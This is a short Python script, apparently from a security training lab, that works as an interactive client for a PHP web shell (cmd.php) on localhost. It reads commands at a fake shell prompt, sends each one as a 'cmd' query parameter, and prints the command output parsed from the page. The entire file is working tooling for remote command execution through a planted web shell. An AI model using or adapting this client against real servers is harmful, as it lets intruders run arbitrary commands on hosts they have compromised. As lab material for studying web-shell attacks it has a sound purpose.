import requests
from bs4 import BeautifulSoup

# http://127.0.0.1/cmd.php?cmd=id
url = 'http://127.0.0.1/cmd.php'

while True:
    CMD = input('[soldesk@localhost ~]$ ')
    params = {'cmd': CMD}
    resp = requests.get(url, params=params)
    # print(resp.headers)
    # print(resp.text)

    soup = BeautifulSoup(resp.text, 'html.parser')
    output = soup.pre.string
    print(output.lstrip())


